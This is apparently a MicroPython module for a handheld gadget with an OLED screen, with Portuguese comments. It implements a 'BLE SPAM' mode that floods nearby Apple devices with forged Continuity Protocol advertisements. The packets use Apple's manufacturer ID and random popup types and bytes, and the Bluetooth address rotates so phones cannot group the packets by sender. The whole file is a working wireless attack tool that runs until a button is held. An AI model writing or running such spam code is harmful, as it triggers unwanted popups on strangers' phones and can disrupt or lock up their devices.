import ubluetooth
import urandom
import time
import struct

import settings
from oled import ui


def _gerar_payload_apple():
    # Tipos de popup do Continuity Protocol
    tipos = [0x07, 0x09, 0x0F, 0x10, 0x0B]
    tipo = urandom.choice(tipos)

    payload = struct.pack("BB", 0x4C, 0x00)  # Apple manufacturer ID
    payload += struct.pack("B", tipo)         # tipo de popup

    # Dados aleatórios para variar o popup
    for _ in range(urandom.randint(3, 8)):
        payload += struct.pack("B", urandom.randint(0, 255))

    return payload


def _montar_advertising(payload):
    # Estrutura: [tamanho][tipo 0xFF][payload]
    return struct.pack("BB", len(payload) + 1, 0xFF) + payload


def executar_ble_spam(oled, botao_select):
    ble = ubluetooth.BLE()
    ble.active(True)

    try:
        # NRPA: endereco aleatorio nao resolvivel, evita que o
        # telefone trate os anuncios como vindos do mesmo dispositivo
        ble.config(addr_mode=0x03)
    except Exception:
        pass

    # Aguarda botao ser solto antes de comecar
    botao_select.aguardar_solto()

    contador = 0
    intervalo = settings.obter("intervalo_ble_spam")

    while True:
        if botao_select.segurando():
            botao_select.aguardar_solto()
            break

        payload = _gerar_payload_apple()
        adv_data = _montar_advertising(payload)

        try:
            # intervalo minimo do BLE e 20000us (20ms)
            ble.gap_advertise(20000, adv_data)
        except Exception:
            pass

        contador += 1

        ui.desenhar_status(oled, "BLE SPAM", [
            ("Apple Mode", 25, 20),
            ("Pacotes:", 10, 36),
            (str(contador), 90, 36),
        ])

        time.sleep(intervalo)

    ble.gap_advertise(None)
    ble.active(False)
